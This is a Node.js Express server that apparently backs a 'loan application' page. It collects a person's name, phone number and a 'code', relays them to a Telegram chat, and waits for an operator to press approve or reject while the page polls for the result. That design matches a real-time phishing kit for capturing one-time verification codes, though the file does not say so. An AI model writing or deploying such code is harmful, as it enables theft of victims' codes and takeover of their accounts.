const express = require('express');
const path = require('path');
const app = express();

const PORT = process.env.PORT || 3000;

app.use(express.json());
app.use(express.static(__dirname));

app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'index.html'));
});

// --- TELEGRAM BOT INTEGRATION ---
const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || 'YOUR_BOT_TOKEN_HERE';
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID || 'YOUR_CHAT_ID_HERE';

let currentStatus = 'pending'; 
// Store details globally so the webhook can access them when rebuilding the message
let currentApplication = { firstName: '', lastName: '', phone: '', code: '' };

// Helper function to generate the message text (used for both sending and editing)
function generateMessageText(app, status) {
    let statusText = '';
    if (status === 'approved') statusText = '✅ *STATUS: APPROVED*';
    else if (status === 'rejected') statusText = '❌ *STATUS: REJECTED*';
    else statusText = '⏳ *STATUS: PENDING*';

    return `
🚨 *New Loan Application* 🚨

👤 *Name:* ${app.firstName} ${app.lastName}
📞 *Phone:* ${app.phone}
🔑 *Code:* ${app.code}

${statusText}
`;
}

// Endpoint for frontend submission
app.post('/api/submit', async (req, res) => {
    const { firstName, lastName, phone, code } = req.body;

    // Save application data to global memory
    currentApplication = { firstName, lastName, phone, code };
    currentStatus = 'pending';

    const messageText = generateMessageText(currentApplication, currentStatus);
    const replyMarkup = {
        inline_keyboard: [
            [
                { text: "✅ APPROVE", callback_data: "approve" },
                { text: "❌ REJECT", callback_data: "reject" }
            ]
        ]
    };

    try {
        const telegramUrl = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;
        const response = await fetch(telegramUrl, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: TELEGRAM_CHAT_ID,
                text: messageText,
                parse_mode: 'Markdown',
                reply_markup: replyMarkup
            })
        });

        if (response.ok) {
            res.status(200).json({ success: true, message: "Sent to Telegram" });
        } else {
            const errorData = await response.json();
            console.error("Telegram API Error:", errorData);
            res.status(500).json({ success: false, message: "Telegram API failed" });
        }
    } catch (error) {
        console.error("Server Error:", error);
        res.status(500).json({ success: false, message: "Internal Server Error" });
    }
});

// Endpoint for frontend polling
app.get('/api/status', (req, res) => {
    res.json({ status: currentStatus });
});

// Webhook for Telegram button clicks
app.post('/api/telegram-webhook', (req, res) => {
    const { callback_query } = req.body;
    
    if (callback_query) {
        const action = callback_query.data; 
        const messageId = callback_query.message.message_id;
        const chatId = callback_query.message.chat.id;
        
        // Update our status
        currentStatus = action === 'approve' ? 'approved' : 'rejected';

        // Rebuild the message with the new status, keeping the details intact
        const updatedText = generateMessageText(currentApplication, currentStatus);

        // Edit the Telegram message
        fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/editMessageText`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: chatId,
                message_id: messageId,
                text: updatedText,
                parse_mode: 'Markdown',
                // Sending an empty inline_keyboard removes the buttons after clicking
                reply_markup: { inline_keyboard: [] } 
            })
        }).catch(err => console.error("Error updating Telegram message:", err));

        res.sendStatus(200);
    } else {
        res.sendStatus(200);
    }
});

app.listen(PORT, () => {
    console.log(`Server is running on port ${PORT}`);
});